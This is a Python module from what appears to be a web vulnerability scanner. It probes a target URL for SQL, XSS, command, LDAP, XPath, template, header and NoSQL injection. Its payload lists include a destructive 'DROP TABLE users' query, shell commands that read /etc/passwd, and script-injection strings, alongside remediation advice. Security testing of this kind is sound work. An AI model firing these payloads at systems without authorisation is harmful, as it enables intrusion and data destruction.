#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
A05:2025 - Injection
Tests for SQL injection, XSS, command injection, LDAP injection, etc.
"""

from .base_test import BaseSecurityTest
import re
import html
from urllib.parse import urlencode, parse_qs, urlparse, urlunparse


class InjectionTest(BaseSecurityTest):
    """Test for Injection vulnerabilities."""

    # SQL Injection payloads
    SQL_PAYLOADS = [
        "' OR '1'='1",
        "' OR '1'='1' --",
        "\" OR \"1\"=\"1",
        "1' ORDER BY 1--",
        "1' UNION SELECT NULL--",
        "1; DROP TABLE users--",
        "' WAITFOR DELAY '0:0:5'--",
        "1' AND SLEEP(5)--",
        "1'||'1",
        "1' AND '1'='1",
    ]

    # SQL Error patterns
    SQL_ERRORS = [
        r'sql syntax.*mysql',
        r'warning.*mysql_',
        r'valid mysql result',
        r'pg_query\(\)',
        r'pg_exec\(\)',
        r'postgresql',
        r'sqlite_',
        r'sqlite3::',
        r'ora-\d{5}',
        r'oracle error',
        r'odbc_',
        r'sql server',
        r'microsoft.*odbc',
        r'unclosed quotation mark',
        r'quoted string not properly terminated',
        r'syntax error.*sql',
        r'database error',
        r'\bdb error\b',
    ]

    # XSS payloads
    XSS_PAYLOADS = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "<svg onload=alert('XSS')>",
        "javascript:alert('XSS')",
        "<body onload=alert('XSS')>",
        "'\"><script>alert('XSS')</script>",
        "<iframe src=\"javascript:alert('XSS')\">",
        "<input onfocus=alert('XSS') autofocus>",
        "<marquee onstart=alert('XSS')>",
        "{{constructor.constructor('alert(1)')()}}",
    ]

    # Command Injection payloads
    CMD_PAYLOADS = [
        "; id",
        "| id",
        "; whoami",
        "| whoami",
        "; ls -la",
        "| ls -la",
        "&& ls -la",
        "$(id)",
        "`id`",
        "; cat /etc/passwd",
        "| cat /etc/passwd",
        "& dir",
        "| type C:\\Windows\\win.ini",
    ]

    # LDAP Injection payloads
    LDAP_PAYLOADS = [
        "*",
        "*)(&",
        "*)(uid=*))(|(uid=*",
        "admin)(&)",
        "admin)(|(password=*)",
    ]

    # XPath Injection payloads
    XPATH_PAYLOADS = [
        "' or '1'='1",
        "' or ''='",
        "x' or name()='username' or 'x'='y",
        "admin' or '1'='1",
    ]

    # ---------- Helpers (nouveaux, non cassants) ----------

    def _looks_like_soft_404(self, text: str) -> bool:
        t = (text or "").lower()
        return any(k in t for k in [
            "404", "not found", "page not found", "introuvable",
            "doesn't exist", "requested url was not found"
        ])

    def _looks_like_login(self, text: str) -> bool:
        t = (text or "").lower()
        return any(k in t for k in [
            "login", "sign in", "connexion", "password", "mot de passe",
            "username", "csrf", "auth", "sso"
        ])

    def _safe_build_url_with_param(self, base_url: str, param: str, value: str) -> str:
        """
        Construit une URL proprement en ajoutant/écrasant un paramètre,
        sans casser les paramètres existants.
        """
        parsed = urlparse(base_url)
        qs = parse_qs(parsed.query, keep_blank_values=True)
        qs[param] = [value]
        new_query = urlencode(qs, doseq=True)
        return urlunparse(parsed._replace(query=new_query))

    def _extract_input_names(self, html_text: str) -> list:
        """Récupère des names d'inputs HTML (simple heuristique)."""
        if not html_text:
            return []
        input_pattern = r'<input[^>]*name=["\']([^"\']+)["\'][^>]*>'
        return re.findall(input_pattern, html_text, re.IGNORECASE)

    def _is_interesting_response(self, resp_text: str) -> bool:
        """
        Évite de conclure sur une réponse qui ressemble à :
        - login page en 200
        - soft-404 en 200
        """
        if not resp_text:
            return False
        if self._looks_like_login(resp_text) or self._looks_like_soft_404(resp_text):
            return False
        return True

    def run(self) -> dict:
        """Execute Injection tests."""
        self._test_sql_injection()
        self._test_xss()
        self._test_command_injection()
        self._test_header_injection()
        self._test_template_injection()
        self._test_ldap_injection()
        self._test_xpath_injection()
        self._test_nosql_injection()

        return self.get_results()

    def _test_sql_injection(self):
        """Test for SQL injection vulnerabilities."""
        vulnerable_params = []

        try:
            base_resp = self.get(self.target_url)
            base_text = base_resp.text or ""

            parsed = urlparse(self.target_url)
            url_params = list(parse_qs(parsed.query).keys())
            form_inputs = self._extract_input_names(base_text)

            # Paramètres candidats (limités)
            candidates = list(dict.fromkeys(url_params + form_inputs + ['id', 'user', 'search', 'q', 'query', 'page']))
            candidates = candidates[:10]

            # Payloads limités (évite de trop spam)
            payloads = self.SQL_PAYLOADS[:5]

            for param in candidates:
                for payload in payloads:
                    try:
                        test_url = self._safe_build_url_with_param(self.target_url, param, payload)
                        resp = self.get(test_url)
                        text = resp.text or ""

                        # Si c’est une page login/404 masquée, on ignore
                        if not self._is_interesting_response(text):
                            continue

                        # Détection d'erreurs SQL
                        for error_pattern in self.SQL_ERRORS:
                            if re.search(error_pattern, text, re.IGNORECASE):
                                vulnerable_params.append({
                                    "param": param,
                                    "payload": payload,
                                    "url": test_url,
                                    "error": error_pattern
                                })
                                break
                    except Exception:
                        continue

        except Exception:
            pass

        if vulnerable_params:
            evidence = "\n".join([
                f"Param: {v['param']} | Payload: {v['payload']} | URL: {v['url']}"
                for v in vulnerable_params[:5]
            ])

            self.add_finding(
                title="SQL Injection Vulnerability",
                description=f"Found {len(vulnerable_params)} potential SQL injection points (based on SQL error patterns)",
                severity="CRITICAL",
                evidence=evidence,
                remediation="Use parameterized queries/prepared statements. Never concatenate user input into SQL."
            )
        else:
            self.add_passed(
                title="No SQL Injection Found",
                description="No SQL injection vulnerabilities detected in tested parameters"
            )

    def _test_xss(self):
        """Test for Cross-Site Scripting vulnerabilities."""
        vulnerable_points = []

        try:
            base_resp = self.get(self.target_url)
            base_text = base_resp.text or ""

            form_inputs = self._extract_input_names(base_text)
            candidates = list(dict.fromkeys(form_inputs + ['search', 'q', 'query', 'message', 'name', 'comment']))
            candidates = candidates[:8]

            payloads = self.XSS_PAYLOADS[:5]

            for param in candidates:
                for payload in payloads:
                    try:
                        test_url = self._safe_build_url_with_param(self.target_url, param, payload)
                        resp = self.get(test_url)
                        text = resp.text or ""

                        if not self._is_interesting_response(text):
                            continue

                        # Reflected XSS "brut"
                        if payload in text:
                            vulnerable_points.append({
                                "type": "Reflected XSS (raw reflection)",
                                "param": param,
                                "payload": payload,
                                "url": test_url
                            })
                            break

                        # Si c'est encodé (ex: &lt;script&gt;), c'est plutôt OK
                        escaped = html.escape(payload, quote=True)
                        if escaped in text:
                            # On ne flag pas comme vulnérable, mais on pourrait logguer en debug si besoin
                            continue

                    except Exception:
                        continue

            # Indicateurs DOM-based (pas preuve, juste warning)
            dom_patterns = [
                r'document\.write\s*\(',
                r'innerHTML\s*=',
                r'outerHTML\s*=',
                r'\beval\s*\(',
                r'setTimeout\s*\(["\']',
                r'setInterval\s*\(["\']',
                r'location\.href\s*=',
                r'location\.hash',
                r'document\.URL',
                r'document\.referrer',
            ]

            dom_issues = []
            for pattern in dom_patterns:
                if re.search(pattern, base_text):
                    dom_issues.append(pattern)

            if dom_issues:
                vulnerable_points.append({
                    "type": "Potential DOM XSS (indicator)",
                    "param": "N/A",
                    "payload": f"Risky patterns: {', '.join(dom_issues[:3])}",
                    "url": self.target_url
                })

        except Exception:
            pass

        if vulnerable_points:
            evidence = "\n".join([
                f"{v['type']} | Param: {v['param']} | URL: {v['url']} | Payload: {v['payload'][:80]}"
                for v in vulnerable_points[:5]
            ])

            self.add_finding(
                title="Cross-Site Scripting (XSS)",
                description=f"Found {len(vulnerable_points)} potential XSS issues (raw reflection + DOM indicators)",
                severity="HIGH",
                evidence=evidence,
                remediation="Encode all output. Use Content-Security-Policy. Validate input."
            )
        else:
            self.add_passed(
                title="No XSS Found",
                description="No XSS vulnerabilities detected in tested parameters"
            )

    def _test_command_injection(self):
        """Test for command injection vulnerabilities."""
        vulnerable_points = []

        # Signatures un peu plus solides
        unix_uid_sig = re.compile(r'uid=\d+')
        passwd_sig = re.compile(r'(?m)^root:.*:0:0:')
        win_ini_sig = re.compile(r'(?im)^\s*\[fonts\]|\[extensions\]|\[mci extensions\]')

        try:
            # paramètres souvent visés
            cmd_params = ['cmd', 'exec', 'command', 'ping', 'host', 'ip', 'file', 'path', 'dir']
            payloads = self.CMD_PAYLOADS[:4]  # limiter

            for param in cmd_params:
                for payload in payloads:
                    try:
                        test_url = self._safe_build_url_with_param(self.target_url, param, payload)
                        resp = self.get(test_url, timeout=15)
                        text = resp.text or ""

                        if not self._is_interesting_response(text):
                            continue

                        # preuves possibles
                        if unix_uid_sig.search(text):
                            vulnerable_points.append({"param": param, "payload": payload, "url": test_url, "proof": "uid=... output"})
                            break
                        if passwd_sig.search(text) or "daemon:" in text:
                            vulnerable_points.append({"param": param, "payload": payload, "url": test_url, "proof": "/etc/passwd signature"})
                            break
                        if "system32" in text.lower() or win_ini_sig.search(text):
                            vulnerable_points.append({"param": param, "payload": payload, "url": test_url, "proof": "Windows output signature"})
                            break

                    except Exception:
                        continue

        except Exception:
            pass

        if vulnerable_points:
            evidence = "\n".join([
                f"Param: {v['param']} | Payload: {v['payload']} | URL: {v['url']} | Proof: {v['proof']}"
                for v in vulnerable_points[:5]
            ])

            self.add_finding(
                title="Command Injection Vulnerability",
                description="Command injection indicators detected in responses",
                severity="CRITICAL",
                evidence=evidence,
                remediation="Never pass user input to system commands. Use safe APIs instead."
            )
        else:
            self.add_passed(
                title="No Command Injection",
                description="No command injection vulnerabilities detected"
            )

    def _test_header_injection(self):
        """Test for HTTP header injection."""
        try:
            payloads = [
                "%0d%0aX-Injected: header",
                "%0aX-Injected: header",
                "\r\nX-Injected: header",
                "%0d%0aSet-Cookie: injected=true",
            ]

            for payload in payloads:
                try:
                    test_url = self._safe_build_url_with_param(self.target_url, "redirect", payload)
                    resp = self.get(test_url, allow_redirects=False)

                    if 'X-Injected' in resp.headers or 'injected=true' in (resp.headers.get('Set-Cookie', '') or ''):
                        self.add_finding(
                            title="HTTP Header Injection",
                            description="CRLF injection allows header manipulation",
                            severity="HIGH",
                            evidence=f"URL: {test_url} | Payload: {payload}",
                            remediation="Sanitize all user input used in HTTP headers"
                        )
                        return

                except Exception:
                    continue

            self.add_passed(
                title="No Header Injection",
                description="No HTTP header injection vulnerabilities found"
            )

        except Exception:
            pass

    def _test_template_injection(self):
        """Test for Server-Side Template Injection (SSTI)."""
        ssti_payloads = [
            ("{{7*7}}", "49"),
            ("${7*7}", "49"),
            ("<%= 7*7 %>", "49"),
            ("#{7*7}", "49"),
            ("{{config}}", "config"),
            ("{{self}}", "self"),
            ("${T(java.lang.Runtime)}", "Runtime"),
            ("{{''.__class__}}", "class"),
        ]

        try:
            base_resp = self.get(self.target_url)
            base_text = base_resp.text or ""

            # limiter params
            test_params = ['name', 'template', 'message', 'content', 'body', 'text']
            for param in test_params:
                for payload, expected in ssti_payloads[:4]:
                    try:
                        test_url = self._safe_build_url_with_param(self.target_url, param, payload)
                        resp = self.get(test_url)
                        text = resp.text or ""

                        if not self._is_interesting_response(text):
                            continue

                        # si on voit "49" mais pas le payload brut => ça ressemble à une évaluation
                        if expected in text and payload not in text:
                            self.add_finding(
                                title="Server-Side Template Injection",
                                description="SSTI indicator detected (template expression appears evaluated)",
                                severity="CRITICAL",
                                evidence=f"Param: {param} | URL: {test_url} | Payload: {payload} | Expected: {expected}",
                                remediation="Don't allow user input in template expressions. Use sandboxed template engines."
                            )
                            return

                    except Exception:
                        continue

            self.add_passed(
                title="No Template Injection",
                description="No SSTI vulnerabilities detected"
            )

        except Exception:
            pass

    def _test_ldap_injection(self):
        """Test for LDAP injection vulnerabilities."""
        try:
            test_params = ['user', 'username', 'uid', 'cn', 'search']
            payloads = self.LDAP_PAYLOADS[:3]

            for param in test_params:
                for payload in payloads:
                    try:
                        test_url = self._safe_build_url_with_param(self.target_url, param, payload)
                        resp = self.get(test_url)
                        text = (resp.text or "").lower()

                        if not self._is_interesting_response(text):
                            continue

                        ldap_errors = [
                            'ldap', 'invalid dn', 'bad search filter',
                            'size limit exceeded', 'no such object'
                        ]

                        for error in ldap_errors:
                            if error in text:
                                self.add_finding(
                                    title="Potential LDAP Injection",
                                    description="LDAP error message suggests injection risk",
                                    severity="HIGH",
                                    evidence=f"Param: {param} | URL: {test_url} | Error keyword: {error}",
                                    remediation="Escape special LDAP characters. Use parameterized LDAP queries."
                                )
                                return

                    except Exception:
                        continue

            self.add_passed(
                title="No LDAP Injection",
                description="No LDAP injection vulnerabilities detected"
            )

        except Exception:
            pass

    def _test_xpath_injection(self):
        """Test for XPath injection vulnerabilities."""
        try:
            test_params = ['query', 'search', 'user', 'path', 'xpath']
            payloads = self.XPATH_PAYLOADS[:3]

            for param in test_params:
                for payload in payloads:
                    try:
                        test_url = self._safe_build_url_with_param(self.target_url, param, payload)
                        resp = self.get(test_url)
                        text = (resp.text or "").lower()

                        if not self._is_interesting_response(text):
                            continue

                        xpath_errors = [
                            'xpath', 'xmlsyntaxerror', 'invalid expression',
                            'expected name or nodetype test'
                        ]

                        for error in xpath_errors:
                            if error in text:
                                self.add_finding(
                                    title="Potential XPath Injection",
                                    description="XPath/XML error message suggests injection risk",
                                    severity="HIGH",
                                    evidence=f"Param: {param} | URL: {test_url} | Error keyword: {error}",
                                    remediation="Use parameterized XPath queries. Validate input."
                                )
                                return

                    except Exception:
                        continue

            self.add_passed(
                title="No XPath Injection",
                description="No XPath injection vulnerabilities detected"
            )

        except Exception:
            pass

    def _test_nosql_injection(self):
        """Test for NoSQL injection vulnerabilities."""
        nosql_payloads = [
            '{"$gt": ""}',
            '{"$ne": null}',
            '{"$where": "1==1"}',
            "'; return this.password; var a='",
            "'; return true; var a='",
        ]

        try:
            test_params = ['id', 'user', 'username', 'search', 'query']

            for param in test_params:
                for payload in nosql_payloads:
                    try:
                        test_url = self._safe_build_url_with_param(self.target_url, param, payload)
                        resp = self.get(test_url)
                        text = (resp.text or "").lower()

                        if not self._is_interesting_response(text):
                            continue

                        nosql_errors = [
                            'mongodb', 'mongoose', 'findone', 'collection',
                            'bsontype', 'castomitundefined'
                        ]

                        for error in nosql_errors:
                            if error in text:
                                self.add_finding(
                                    title="Potential NoSQL Injection",
                                    description="NoSQL database error indicator detected",
                                    severity="HIGH",
                                    evidence=f"Param: {param} | URL: {test_url} | Error keyword: {error}",
                                    remediation="Sanitize input. Use strict type checking. Avoid dangerous operators like $where."
                                )
                                return

                    except Exception:
                        continue

            self.add_passed(
                title="No NoSQL Injection",
                description="No NoSQL injection vulnerabilities detected"
            )

        except Exception:
            pass
